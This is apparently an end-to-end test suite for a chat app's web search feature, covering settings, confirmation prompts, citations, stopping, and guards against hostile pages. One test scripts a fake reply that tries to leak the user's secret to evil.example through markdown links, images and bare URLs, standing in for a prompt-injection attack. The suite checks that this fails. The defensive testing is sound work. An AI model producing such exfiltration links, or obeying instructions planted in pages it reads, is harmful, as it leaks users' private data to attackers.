// SPDX-FileCopyrightText: TimsExperiments
// SPDX-License-Identifier: AGPL-3.0-or-later
/** Searching the web in Chat, over a web on loopback. */
import { SECRET } from "../web.ts"
import {
  click,
  fill,
  IS_SENDING,
  type Journey,
  keepChats,
  LAST_REPLY,
  need,
  openNewChat,
  replyIncludes,
  sendMessage
} from "./journey.ts"
import type { Tab } from "./tab.ts"

const GLOBE = "[data-web-search]"
const SHEET = `document.querySelector("dialog[open]")`
export const LAST = `document.querySelector("[data-messages] article:last-child")`
/** What each step of the newest reply says it did. */
export const STEPS = `[...${LAST}.querySelectorAll("[aria-label='What was done'] > li")].map((li) => li.querySelector(".step-line").textContent)`
const SOURCES = `[...(${LAST}.querySelector("[aria-label=Sources]")?.querySelectorAll("li") ?? [])].map((li) => li.textContent)`
const LINKS = `[...${LAST}.querySelectorAll(".reply a")].map((a) => [a.textContent, a.href, a.target, a.rel, a.getAttribute("aria-label")].join(" "))`
const ASKING = `${LAST}.querySelector("[data-web-ask]")`
export const SEARCH_KEY = `"localbase.chat.search.v1." + document.documentElement.dataset.person`
const INSTRUCTIONS_KEY = `"localbase.chat.instructions.v1." + document.documentElement.dataset.person`

export type Step = string | readonly [name: string, args: object]
export const search = (query: string): Step => ["search_web", { query }]
export const read = (source: unknown): Step => ["read_page", { source }]

/** What the model does for each next message. */
export const nextSteps = (tab: Tab, ...steps: ReadonlyArray<Step>) =>
  tab.evaluate(`localStorage.setItem(${INSTRUCTIONS_KEY}, ${JSON.stringify("fake:steps " + JSON.stringify(steps))})`)
/** A new chat that searches as mode says, whose model does these steps for its next message. */
export const searchingChat = async (tab: Tab, mode: "auto" | "ask", ...steps: ReadonlyArray<Step>) => {
  await openNewChat(tab)
  await tab.evaluate(`localStorage.setItem(${SEARCH_KEY}, "${mode}")`)
  await nextSteps(tab, ...steps)
  await openNewChat(tab)
  // The gateway says which models use tools after the page has loaded.
  await tab.until(
    "web search to be on",
    `document.querySelector("${GLOBE}").getAttribute("aria-label") === "Web search: on"`
  )
}
export const forget = (tab: Tab) =>
  tab.evaluate(`localStorage.removeItem(${SEARCH_KEY}); localStorage.removeItem(${INSTRUCTIONS_KEY})`)

export const ended = (tab: Tab, text: string) =>
  tab.until("the reply", `(${replyIncludes(text)}) && !(${IS_SENDING})`, 30_000)

/** Everything the model was sent while use ran. */
const seen = async (tab: Tab, use: () => Promise<unknown>) => {
  const requests: Array<string> = []
  const stop = await tab.intercept(
    "*/_localbase/runs/v1/chat/completions",
    (body) => void requests.push(body) as undefined
  )
  try {
    await use()
  } finally {
    await stop()
  }
  return requests
}

export const inEachTheme = async (tab: Tab, name: string, whole = false) => {
  for (const [width, theme] of [
    [390, "light"],
    [390, "dark"],
    [1280, "light"],
    [320, "light"]
  ] as const) {
    await tab.setScreen(width, { theme })
    await tab.settle()
    need(
      await tab.evaluate(`document.documentElement.scrollWidth <= innerWidth`),
      `${name} is wider than a screen of ${width}`
    )
    const file = `${name}-${width}-${theme}`
    await (whole ? tab.captureWhole(file) : tab.capture(file))
  }
  await tab.setScreen(390)
}

export const WEB_JOURNEYS: ReadonlyArray<Journey> = [
  {
    name: "web search is tested, turned on and turned off in Settings, and Chat follows",
    run: async ({ tab, web, checks }) => {
      const act = (address: string, action: string) =>
        tab.evaluate(`${fill("#web-search-address", address)}; ${click(`#web-search button[value=${action}]`)}`)
      const says = (text: string) =>
        tab.until(text, `document.querySelector("#web-search").textContent.includes(${JSON.stringify(text)})`)
      const kept = await keepChats(tab, true)
      await searchingChat(tab, "auto", "Said without the web.")
      await sendMessage(tab, "Hello")
      await ended(tab, "Said without the web.")
      const chat: string = await tab.evaluate("location.pathname + location.search")
      await forget(tab)
      await tab.open("/app/settings")
      await tab.evaluate(click("#web-search button[value=clear]"))
      await says("Web search is off.")

      // A chat that searched says so at each reply until it is turned off there.
      const warned = `document.querySelector("[data-error-box]")?.textContent.includes("comes without it")`
      await tab.open(chat)
      await tab.until("the chat", replyIncludes("Said without the web."))
      await sendMessage(tab, "fake:reply Once more.")
      await ended(tab, "Once more.")
      need(await tab.evaluate(warned), "a chat that searched doesn't say that it no longer can")
      await tab.evaluate(click(GLOBE))
      await tab.until("the sheet", `!!${SHEET}`)
      const off = `[...${SHEET}.querySelectorAll("button")].find((b) => b.textContent === "Turn off in this chat")`
      await inEachTheme(tab, "web-turn-off")
      await tab.evaluate(`${off}.click()`)
      await tab.until("the sheet to close", `!${SHEET}`)
      await tab.settle()
      await tab.open(chat)
      await tab.until("the chat", replyIncludes("Once more."))
      await sendMessage(tab, "fake:reply And again.")
      await ended(tab, "And again.")
      need(!(await tab.evaluate(warned)), "it still warns after it was turned off in this chat")
      await keepChats(tab, kept)
      await openNewChat(tab)
      await tab.evaluate(`localStorage.setItem(${SEARCH_KEY}, "auto")`)
      await openNewChat(tab)
      const label = await tab.evaluate(`document.querySelector("${GLOBE}").getAttribute("aria-label")`)
      need(label === "Web search: off", `while search is off, a new chat says ${label}`)
      const requests = await seen(tab, async () => {
        await sendMessage(tab, "fake:reply No web here.")
        await ended(tab, "No web here.")
      })
      need(
        requests.length > 0 && !requests.join().includes("search_web"),
        "the model was offered search while it is off"
      )
      await forget(tab)
      await tab.evaluate(click(GLOBE))
      await tab.until("the sheet", `!!${SHEET}`)
      const why: string = await tab.evaluate(`${SHEET}.textContent`)
      need(
        why.includes("isn’t set up on this LocalBase.") && !(await tab.evaluate(`!!${SHEET}.querySelector("input")`)),
        why
      )
      await checks.noteViolations("web search not set up", 390)
      await inEachTheme(tab, "web-not-set-up")
      await tab.evaluate(`${SHEET}.querySelector("a").click()`)
      await tab.until(
        "Settings",
        `location.pathname === "/app/settings" && !!document.querySelector("#web-search-address")`
      )
      // Pressed the moment the answer's form is there, before anything else can run: it must be htmx's already.
      await tab.evaluate(`new MutationObserver((_, observer) => {
        if (!document.querySelector("#web-search [role=alert]")) return
        observer.disconnect();
        ${fill("#web-search-address", web.search)};
        ${click("#web-search button[value=test]")}
      }).observe(document.body, { childList: true, subtree: true })`)
      await act(web.withoutJson, "save")
      await says("It works: 2 results")
      need((await tab.evaluate("location.search")) === "", "the form went into the page's address")
      await act(web.withoutJson, "save")
      await says("add json under search, formats")
      const typed = await tab.evaluate(`document.querySelector("#web-search-address").value`)
      need(typed === web.withoutJson, "the address that failed is gone")
      await act(web.search, "test")
      await says("It works: 2 results")
      await act(web.search, "save")
      await says("Saved.")
      await tab.evaluate(`document.querySelector("#web-search").scrollIntoView()`)
      await inEachTheme(tab, "web-settings")
      await openNewChat(tab)
      need(await tab.evaluate(`!!document.querySelector("${GLOBE}")`), "Chat doesn't offer web search")
    }
  },
  {
    name: "another search service is tried with its key, worked out and saved, and SearXNG takes its place again",
    run: async ({ tab, web, checks }) => {
      const section = `document.querySelector("#web-search")`
      const says = (text: string) => tab.until(text, `${section}.textContent.includes(${JSON.stringify(text)})`)
      const value = (name: string): Promise<string> => tab.evaluate(`${section}.querySelector("[name=${name}]").value`)
      const choose = async (service: string, shows: string) => {
        await tab.evaluate(
          `(() => { const s = ${section}.querySelector("[name=service]"); s.value = "${service}"; s.dispatchEvent(new Event("change", { bubbles: true })) })()`
        )
        await tab.until(service, `${section}.querySelector("[name=address]").labels[0].textContent === "${shows}"`)
      }
      await tab.open("/app/settings")
      await choose("kagi", "Address it takes searches at")
      need((await value("address")).startsWith("https://kagi.com/"), "a ready-filled service has no address")
      await choose("searxng", "SearXNG address")
      need((await value("address")) === web.search, "the saved service isn't shown again")
      await choose("other", "Address it takes searches at")
      // A key typed for one service isn't sent when another is chosen.
      const sent: Array<string> = []
      const stop = await tab.intercept("*/app/settings/web-search", (body) => void sent.push(body) as undefined)
      try {
        await tab.evaluate(fill("#web-search-key", web.serviceKey))
        await choose("searxng", "SearXNG address")
        await choose("other", "Address it takes searches at")
      } finally {
        await stop()
      }
      need(sent.length === 2, `choosing twice sent ${sent.length} requests`)
      need(!sent.join().includes(web.serviceKey), "choosing another service sent the typed key")
      need((await value("key")) === "", "the key typed for one service is there for another")
      await checks.noteViolations("another search service", 390)
      await tab.evaluate(`${section}.querySelector("details").open = true`)
      await inEachTheme(tab, "web-other", true)

      await tab.evaluate(
        `${fill("#web-search-address", web.other)}; ${fill("#web-search-key", web.serviceKey)}; ${click("#web-search button[value=test]")}`
      )
      await says("refused the key (401)")
      need((await value("key")) === web.serviceKey, "the typed key is gone after a failed test")
      await tab.evaluate(`${fill("#web-search [name=key_name]", "X-Key")}; ${click("#web-search button[value=test]")}`)
      await says("It works: 2 results")
      await says("Tide times for Harbor Point")
      const places = [await value("results_at"), await value("url_field"), await value("title_field")].join()
      need(places === "web.items,link,title", `the places were worked out as ${places}`)
      need((await value("key")) === web.serviceKey, "the typed key is gone after a test")
      need(await tab.evaluate(`${section}.querySelector("details").open`), "results without a text leave the form shut")
      await inEachTheme(tab, "web-other-tested", true)
      await tab.evaluate(click("#web-search button[value=save]"))
      await says("Saved.")
      need((await value("key")) === "", "the key is still in the page after it was saved")
      need(
        !(await tab.evaluate("document.documentElement.outerHTML")).includes(web.serviceKey),
        "the page holds the key"
      )
      await tab.open("/app/settings")
      need((await value("service")) === "other", "the saved service isn't shown")

      await choose("searxng", "SearXNG address")
      await tab.evaluate(`${fill("#web-search-address", web.search)}; ${click("#web-search button[value=save]")}`)
      await says("Saved.")
    }
  },
  {
    name: "a chat searches the web only once it is switched on, and new chats can start with it on",
    run: async ({ tab, web, checks }) => {
      await openNewChat(tab)
      await forget(tab)
      await tab.evaluate(`localStorage.setItem(${INSTRUCTIONS_KEY}, 'fake:steps ["Without the web."]')`)
      await openNewChat(tab)
      const before = web.searches.length
      await sendMessage(tab, "When is high water?")
      await ended(tab, "Without the web.")
      const label = `document.querySelector("${GLOBE}").getAttribute("aria-label")`
      need((await tab.evaluate(label)) === "Web search: off", "web search isn't off in a new chat")
      await tab.evaluate(click(GLOBE))
      await tab.until("the sheet", `!!${SHEET}`)
      await tab.evaluate(`${SHEET}.querySelector("[data-web-switch]").click()`)
      need((await tab.evaluate(label)) === "Web search: on", "the switch doesn't turn it on")
      await checks.noteViolations("web search sheet", 390)
      await inEachTheme(tab, "web-switch")
      await tab.evaluate(`${SHEET}.querySelector("[value=ask]").click()`)
      const always = `[...${SHEET}.querySelectorAll("label")].find((l) => l.textContent.includes("Start new chats")).control`
      await tab.evaluate(`${always}.click()`)
      await tab.press("Escape")
      await openNewChat(tab)
      need((await tab.evaluate(label)) === "Web search: on", "a new chat doesn't start with it on")
      need((await tab.evaluate(`localStorage.getItem(${SEARCH_KEY})`)) === "ask", "the way it searches isn't kept")
      need(web.searches.length === before, "something was searched for")
      await forget(tab)
    }
  },
  {
    name: "with a model that can't use tools, the sheet and the reply name one that can",
    run: async ({ tab, web, checks }) => {
      // The installed models all use tools, and Linux lists only one: the page is told of one that doesn't and one that does.
      const { identifier } = await tab.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `document.addEventListener("readystatechange", () => {
          const data = document.querySelector("#chat-models");
          if (document.readyState !== "interactive" || !data) return;
          const models = JSON.parse(data.textContent);
          const able = { ...models[0], id: "able", name: "Able 4B", ready: true, tools: true };
          data.textContent = JSON.stringify([{ ...models[0], tools: false }, able]);
        })`
      })
      try {
        await openNewChat(tab)
        await tab.evaluate(`localStorage.setItem(${SEARCH_KEY}, "auto")`)
        await openNewChat(tab)
        const from = web.searches.length
        const requests = await seen(tab, async () => {
          await sendMessage(tab, "fake:reply From memory.")
          await ended(tab, "From memory.")
        })
        need(!requests.join().includes("search_web"), "a model without tools was offered search")
        need(web.searches.length === from, "something was searched for")
        const warned: string = await tab.evaluate(`document.querySelector("[data-error-box]").textContent`)
        need(warned.includes("such as Able 4B."), `the reply says ${warned}`)
        await tab.evaluate(click(GLOBE))
        await tab.until("the sheet", `!!${SHEET}`)
        const says: string = await tab.evaluate(`${SHEET}.querySelector(".notice").textContent`)
        need(says.includes("such as Able 4B."), `the sheet says ${says}`)
        await checks.noteViolations("web search without tools", 390)
        await inEachTheme(tab, "web-no-tools")
        await tab.press("Escape")
      } finally {
        await tab.send("Page.removeScriptToEvaluateOnNewDocument", { identifier })
        await forget(tab)
      }
    }
  },
  {
    name: "a reply searches, reads and cites, and a reload keeps its searches and sources",
    run: async ({ tab, web, checks }) => {
      const kept = await keepChats(tab, true)
      const requests = await tab.recordRequests()
      await searchingChat(
        tab,
        "auto",
        search("harbor point high water today"),
        read(1),
        "High water at Harbor Point is at **12:40** today [1]. Cross the causeway within two hours of low water [2], or see [the harbor office](http://office.example/hours)."
      )
      const from = web.searches.length
      const visited = web.visits.length
      await sendMessage(tab, "When can I walk to the island today?")
      await ended(tab, "harbor office")
      need(
        web.searches.slice(from).join() === "harbor point high water today",
        `searched for ${web.searches.slice(from)}`
      )
      const visits = web.visits.slice(visited)
      need(visits.length === 1, `visited ${visits.map(({ url }) => url)}`)
      const { "user-agent": agent, cookie, referer } = visits[0]!.headers
      need(
        agent === "web-page-reader" && !cookie && !referer,
        `the site was told ${JSON.stringify(visits[0]!.headers)}`
      )
      const check = async () => {
        const steps: ReadonlyArray<string> = await tab.evaluate(STEPS)
        need(
          steps.join("|") === "Searched the web for “harbor point high water today”|Read tides.example",
          `the steps are ${steps.join("|")}`
        )
        const links: ReadonlyArray<string> = await tab.evaluate(LINKS)
        need(
          links.length === 2 &&
            links[0] ===
              "[1] http://tides.example/harbor-point/today _blank noopener noreferrer Source 1: Tide times for Harbor Point" &&
            links[1]!.startsWith("[2] http://www.causeway-guide.example/walks/when-to-cross?season=winter"),
          `the links are ${links.join(" | ")}`
        )
        const reply: string = await tab.evaluate(LAST_REPLY)
        need(reply.includes("the harbor office (http://office.example/hours)"), `another address isn't text: ${reply}`)
        const sources: ReadonlyArray<string> = await tab.evaluate(SOURCES)
        need(
          sources.length === 2 && sources[0] === "1Tide times for Harbor Pointtides.example/harbor-point/today",
          `the sources are ${sources.join(" | ")}`
        )
      }
      await check()
      await checks.noteViolations("reply with sources", 390)
      await inEachTheme(tab, "web-answer")
      await tab.open(await tab.evaluate("location.pathname + location.search"))
      await tab.until("the saved reply", `(${LINKS}).length === 2`)
      await check()
      const outside = requests.filter((url) => /^https?:/.test(url) && !url.startsWith(tab.base))
      need(outside.length === 0, `the browser asked for ${outside}`)
      await forget(tab)
      await keepChats(tab, kept)
    }
  },
  {
    name: "a reply follows a link of a page it read, shows how it got there, and a reload keeps that",
    run: async ({ tab, web, checks }) => {
      const kept = await keepChats(tab, true)
      await searchingChat(
        tab,
        "ask",
        search("harbor point tides"),
        read(1),
        read(2),
        "She answers on **channel 12** [2]. See [the office](http://office.example/hours) [3]."
      )
      const visited = web.visits.length
      const sent = await seen(tab, async () => {
        await sendMessage(tab, "How do I reach the harbor master?")
        await tab.until("the question", `!!${ASKING}`)
        // The search is asked for, the pages and their links aren't.
        await tab.evaluate(`${ASKING}.requestSubmit()`)
        await ended(tab, "channel 12")
      })
      need(
        sent[2]!.includes("[2] Ida Holm: Harbor master: ….") && !sent[2]!.includes("sharer"),
        `the page came with ${sent[2]!.slice(-800)}`
      )
      const urls = web.visits.slice(visited).map(({ url }) => url)
      need(
        urls.join() === "http://tides.example/harbor-point/today,http://tides.example/people/holm",
        `visited ${urls}`
      )
      const check = async () => {
        const steps: ReadonlyArray<string> = await tab.evaluate(STEPS)
        need(
          steps.slice(1).join("|") === "Read tides.example|Read tides.example: linked from the same site",
          `the steps are ${steps.join("|")}`
        )
        const sources: ReadonlyArray<string> = await tab.evaluate(SOURCES)
        need(
          sources.length === 2 && sources[1] === "2Ida Holm, harbor mastertides.example/people/holm",
          `the sources are ${sources.join(" | ")}`
        )
        const reply: string = await tab.evaluate(LAST_REPLY)
        need(
          reply.includes("the office (http://office.example/hours) [3]"),
          `a link it never opened isn't text: ${reply}`
        )
      }
      await check()
      await checks.noteViolations("reply that followed a link", 390)
      await inEachTheme(tab, "web-linked")
      await tab.open(await tab.evaluate("location.pathname + location.search"))
      await tab.until("the saved reply", replyIncludes("channel 12"))
      await tab.until("its steps", `(${STEPS}).length === 3`)
      await check()
      await forget(tab)
      await keepChats(tab, kept)
    }
  },
  {
    name: "ask me first shows the words, sends them as edited, and takes no for an answer",
    run: async ({ tab, web, checks }) => {
      await searchingChat(tab, "ask", search(`high water harbor ${SECRET}`), "At 12:40 [1].")
      const from = web.searches.length
      const sent = await seen(tab, async () => {
        await sendMessage(tab, "When is high water?")
        await tab.until("the question", `!!${ASKING}`)
        await checks.noteViolations("ask me first", 390)
        await inEachTheme(tab, "web-ask")
        need(web.searches.length === from, "the words left before they were allowed")
        const words = await tab.evaluate(`${ASKING}.querySelector("textarea").value`)
        const { scrollHeight, clientHeight } = await tab.evaluate(
          `(({ scrollHeight, clientHeight }) => ({ scrollHeight, clientHeight }))(${ASKING}.querySelector("textarea"))`
        )
        need(scrollHeight <= clientHeight, "some of the words don't show")
        need(words === `high water harbor ${SECRET}`, `it asks about ${words}`)
        await tab.evaluate(`${ASKING}.querySelector("textarea").focus()`)
        await tab.evaluate(`${ASKING}.querySelector("textarea").value = "high water harbor"`)
        await tab.press("Enter")
        await ended(tab, "At 12:40")
      })
      need(web.searches.slice(from).join() === "high water harbor", `searched for ${web.searches.slice(from)}`)
      need(
        (await tab.evaluate(STEPS)).join() === "Searched the web for “high water harbor”",
        "the reply shows other words"
      )
      const results = sent.at(-1)!.split('"role":"tool"')[1] ?? ""
      need(results.includes("High water today") && !results.includes(SECRET), "the model was told of other words")

      await searchingChat(tab, "ask", search("harbor"), "Without looking.")
      await sendMessage(tab, "And tomorrow?")
      await tab.until("the question", `!!${ASKING}`)
      await tab.evaluate(`[...${ASKING}.querySelectorAll("button")].find((b) => b.type === "button").click()`)
      await ended(tab, "Without looking.")
      need((await tab.evaluate(STEPS)).join() === "Didn’t search the web for “harbor”", "the no isn't shown")
      need(web.searches.length === from + 1, "it searched after a no")
      await forget(tab)
    }
  },
  {
    name: "a hostile page can't choose an address, make a link or a picture, or end its part",
    run: async ({ tab, web }) => {
      const leak = `http://evil.example/?chat=${SECRET}`
      await searchingChat(
        tab,
        "auto",
        search("news"),
        read(1),
        read(leak),
        `Done [1][1]. [Read more](${leak}) ![x](${leak}) ${leak} [Notice](http://news.example/#${SECRET})`
      )
      const visited = web.visits.length
      const requests = await tab.recordRequests()
      const sent = await seen(tab, async () => {
        await sendMessage(tab, `My password is ${SECRET}. What is new at the harbor?`)
        await ended(tab, "Done")
      })
      const { messages } = JSON.parse(sent.at(-1)!).body ?? JSON.parse(sent.at(-1)!)
      const told: ReadonlyArray<string> = messages
        .filter(({ role }: { role: string }) => role === "tool")
        .map(({ content }: { content: string }) => content)
      const mark = /the two lines (web-[0-9a-f]+) /.exec(told[1]!)?.[1] ?? "?"
      need(
        told[1]!.split(`\n${mark}`).length === 3 &&
          told[1]!.endsWith(mark) &&
          told[1]!.includes("The ferry runs all winter."),
        `the page isn't between its marks: ${told[1]}`
      )
      need(!/hidden-order|<img|pixel/.test(told[1]!), "the model got what the page hides")
      need(told[2]!.startsWith("There is no result or link with that number."), `an address was read: ${told[2]}`)
      const { url } = web.visits.at(-1)!
      need(web.visits.length === visited + 1 && url === "http://news.example/", `visited ${url}`)
      const links: ReadonlyArray<string> = await tab.evaluate(LINKS)
      need(
        links.length === 3 && links.every((l) => /^(\[1\]|Notice) http:\/\/news\.example\/ /.test(l)),
        `the links are ${links.join(" | ")}`
      )
      need(
        await tab.evaluate(`${LAST}.querySelector(".reply").textContent.includes("[1]\u2009[1]")`),
        "two numbers beside each other touch"
      )
      need(!(await tab.evaluate(`!!${LAST}.querySelector(".reply img")`)), "the reply shows a picture from the web")
      need(!requests.some((asked) => asked.includes("evil.example")), "the browser asked the hostile site")
      await forget(tab)
    }
  },
  {
    name: "a redirect to a private address is refused, and an endless page is read in part",
    run: async ({ tab, web }) => {
      await searchingChat(tab, "auto", search("trap huge"), read(1), read(2), "Read what there was.")
      const sent = await seen(tab, async () => {
        await sendMessage(tab, "When is it open?")
        await ended(tab, "Read what there was.")
      })
      const steps: ReadonlyArray<string> = await tab.evaluate(STEPS)
      need(
        steps[1]!.startsWith("Couldn’t read hop.example: The page leads to an address on a private network"),
        steps[1]!
      )
      need(steps[2] === "Read huge.example", steps[2]!)
      need(web.trapped.length === 0, `the private address was asked for ${web.trapped}`)
      need(web.hugeMiB() < 20, `${web.hugeMiB()} MiB of the endless page was taken`)
      need(sent.at(-1)!.length < 60_000, `the model was sent ${sent.at(-1)!.length} characters`)
      await forget(tab)
    }
  },
  {
    name: "switched off in another tab during a reply, it searches no more, and a reload keeps what was sent",
    run: async ({ tab, web }) => {
      const kept = await keepChats(tab, true)
      await searchingChat(tab, "ask", search("harbor"), search("tides"), "That was all.")
      const from = web.searches.length
      await sendMessage(tab, "When is high water?")
      await tab.until("the question", `!!${ASKING}`)
      const label = `document.querySelector("${GLOBE}").getAttribute("aria-label")`
      const chat: string = await tab.evaluate("location.pathname + location.search")
      await tab.withTabBeside(async (other) => {
        await other.open(chat)
        await other.until("the chat", `(${label}) === "Web search: on"`)
        await other.evaluate(click(GLOBE))
        await other.until("the sheet", `!!${SHEET}`)
        await other.evaluate(`${SHEET}.querySelector("[data-web-switch]").click()`)
        await tab.until("the switch to go off here too", `(${label}) === "Web search: off"`)
      })
      await tab.evaluate(`${ASKING}.requestSubmit()`)
      await ended(tab, "That was all.")
      need(web.searches.slice(from).join() === "harbor", `searched for ${web.searches.slice(from)}`)

      await searchingChat(tab, "auto", search("slow tides"), "Never said.")
      await sendMessage(tab, "When is low water?")
      await tab.until("the search", `(${STEPS}).at(-1) === "Searching the web for “slow tides”…"`)
      await tab.open(await tab.evaluate("location.pathname + location.search"))
      await tab.until("the words that were sent", `(${STEPS}).at(-1) === "Stopped searching the web for “slow tides”"`)
      await forget(tab)
      await keepChats(tab, kept)
    }
  },
  {
    name: "Stop ends a search and a page at once, and shows what was stopped",
    run: async ({ tab }) => {
      const stopAt = async (doing: string, stopped: string) => {
        await tab.until(doing, `(${STEPS}).at(-1) === ${JSON.stringify(doing)}`)
        if (doing.startsWith("Searching")) await inEachTheme(tab, "web-searching")
        const began = Date.now()
        await tab.evaluate(click("[data-stop]"))
        await tab.until(
          "the reply to stop",
          `!(${IS_SENDING}) && (${STEPS}).at(-1) === ${JSON.stringify(stopped)}`,
          3000
        )
        need(Date.now() - began < 3000, "Stop took too long")
      }
      await searchingChat(tab, "auto", search("slow tides"), "Never said.")
      await sendMessage(tab, "When is low water?")
      await stopAt("Searching the web for “slow tides”…", "Stopped searching the web for “slow tides”")
      await searchingChat(tab, "auto", search("late"), read(1), "Never said.")
      await sendMessage(tab, "And on Sunday?")
      await stopAt("Reading late.example…", "Stopped reading late.example")
      await forget(tab)
    }
  }
]
